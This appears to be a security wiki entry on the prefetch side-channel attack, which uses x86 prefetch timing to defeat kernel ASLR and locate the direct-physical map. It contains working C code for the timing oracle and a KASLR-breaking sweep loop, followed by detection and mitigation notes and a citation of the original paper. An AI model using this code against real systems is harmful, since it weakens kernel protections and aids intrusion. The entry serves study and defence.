# Prefetch Side-Channel Attack

> The x86 software-`prefetch` instructions operate on inaccessible kernel addresses without faulting, and their execution time leaks both whether an address is mapped and at which page-table level — defeating Kernel ASLR and locating the direct-physical map even under SMAP.

## Mechanism

!!! note "Why it works"
    The `prefetch` family (`prefetcht0`, `prefetcht1`, `prefetcht2`,
    `prefetchnta`) is a *hint*: it asks the CPU to pull a line toward the cache
    but **never raises a fault**, even for a privileged or unmapped address.
    Crucially, before a line can be prefetched the CPU must **translate** the
    virtual address by walking the page tables. Two observable invariants fall
    out of this:

    - **Address-translation oracle** — the *time* `prefetch` takes depends on
      whether the target virtual address has a valid translation to physical
      memory. A mapped address completes the (cached) translation/fetch quickly;
      an unmapped one does not. Because the instruction doesn't trap, an
      unprivileged process can probe *kernel* addresses directly.
    - **Translation-level oracle** — the latency also reflects *which* page-table
      level the translation resolved at (PTE / PMD / PUD / PGD), revealing page
      sizes and the structure of the kernel's mapping.

    The decisive consequence: Linux keeps a **direct-physical map** (a 1:1 linear
    map of all RAM at `PAGE_OFFSET`). By prefetch-timing the candidate base
    range, an attacker finds where that map lives — i.e. **breaks KASLR** — and
    can translate a known physical address (e.g. one obtained another way) back
    to its kernel virtual alias. Because `prefetch` doesn't perform an
    architectural access, **SMAP/SMEP do not stop it.**

## Walkthrough

The primitive times a `prefetch` to a kernel address. Repeat over candidate
offsets; the minimum-latency offset is the real mapping.

```c
// gcc -O2 prefetch_oracle.c -o po   (x86-64)
#include <stdint.h>
#include <x86intrin.h>   // __rdtscp, _mm_prefetch

static inline uint64_t time_prefetch(const void *p) {
    unsigned aux;
    uint64_t t0 = __rdtscp(&aux);
    _mm_prefetch((const char *)p, _MM_HINT_T0);  // prefetcht0; never faults
    uint64_t t1 = __rdtscp(&aux);
    return t1 - t0;
}
```

To defeat KASLR of the direct-physical map, sweep the aligned candidate bases and
take the lowest median latency (flush in between to remove caching bias):

```c
// kernel direct map starts somewhere in [0xffff888000000000 .. ] aligned to 1 GiB
for (uint64_t off = 0; off < RANGE; off += (1ULL<<30)) {
    void *addr = (void*)(DIRECTMAP_MIN + off);
    uint64_t best = ~0ULL;
    for (int i = 0; i < N; i++) {
        _mm_clflush(addr);                 // remove residual caching
        uint64_t t = time_prefetch(addr);
        if (t < best) best = t;
    }
    record(off, best);                     // valley => real direct-map base
}
```

Expected shape of the result — one offset is consistently faster (it is mapped):

```text
offset 0x00000000  median ~241 cycles   (unmapped / higher level)
offset 0x40000000  median ~240 cycles
offset 0x80000000  median ~181 cycles   <-- direct-map base (KASLR defeated)
offset 0xC0000000  median ~242 cycles
```

??? example "Distinguishing translation levels (translation-level oracle)"
    ```text
    # Latency clusters by the page-table level the walk terminates at:
    resolved at PTE (4 KiB) : fastest cluster
    resolved at PMD (2 MiB) : intermediate
    resolved at PUD (1 GiB) : distinct higher cluster
    # The cluster an address falls into reveals page size / mapping granularity.
    ```

!!! warning
    The signal is timing-only and noisy; calibrate a hit/miss threshold and use
    medians over many samples. Frequency scaling and TLB state add jitter.

## Detection

- Tight `rdtscp` + `prefetch` loops sweeping kernel address ranges are an
  anomalous behavioral signature; performance-counter monitoring of excessive
  `clflush`/prefetch retirement can flag it.

## Mitigation

- **Stronger KASLR / KAISER-KPTI**: unmapping the kernel from user page tables
  (the KAISER work this paper motivated, shipped as KPTI) removes the kernel
  translations the oracle probes from the user-mode address space.
- Restrict high-resolution timers / `rdtsc` where feasible.

## References

- Daniel Gruss, Clémentine Maurice, Anders Fogh, Moritz Lipp, Stefan Mangard. *Prefetch Side-Channel Attacks: Bypassing SMAP and Kernel ASLR.* ACM CCS 2016 — <https://gruss.cc/files/prefetch.pdf>
